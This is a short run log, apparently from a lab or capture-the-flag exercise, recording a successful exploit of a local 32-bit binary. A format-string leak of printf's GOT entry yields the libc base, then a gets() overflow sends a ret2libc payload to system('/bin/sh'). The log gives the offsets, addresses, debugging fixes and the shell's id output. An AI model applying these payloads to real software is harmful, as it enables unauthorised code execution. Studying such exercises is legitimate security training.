# Run log — ./fmt (32-bit format-string + stack overflow)

started_at: 1796177031.574928570
shell_at: 1796177258.231120041

## Result
Shell obtained via ret2libc after a format-string libc leak.

- Stage 1 (`Leak>`): `printf(buf)` format string `p32(printf@got) + ".%7$s"` leaks the resolved `printf` address from the GOT; libc base = leak - 0x5c440.
- Stage 2 (`Overflow>`): `gets(buf)` with buffer at `ebp-0x6c`, return address at offset 112:
  `b"A"*112 + p32(system) + p32(0xdeadbeef) + p32("/bin/sh")`.

Final run values:
- printf@libc = 0xf7d34440
- libc base   = 0xf7cd8000
- system      = 0xf7d2bd20
- /bin/sh     = 0xf7ea3167

## Failed attempts before confirmed shell
Failed exploit attempts: 2

1. Failure 1 — leak parsed wrong (got 0x0804c004). Changed numeric value: leak-parse offset `+6` -> `+11`.
2. Failure 2 — shell spawned but `id` was swallowed by libc stdio read-ahead, so no output. Changed numeric value: delay between overflow payload and `id` command `0` -> `0.5` seconds.

## Final `id` output
```
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
```
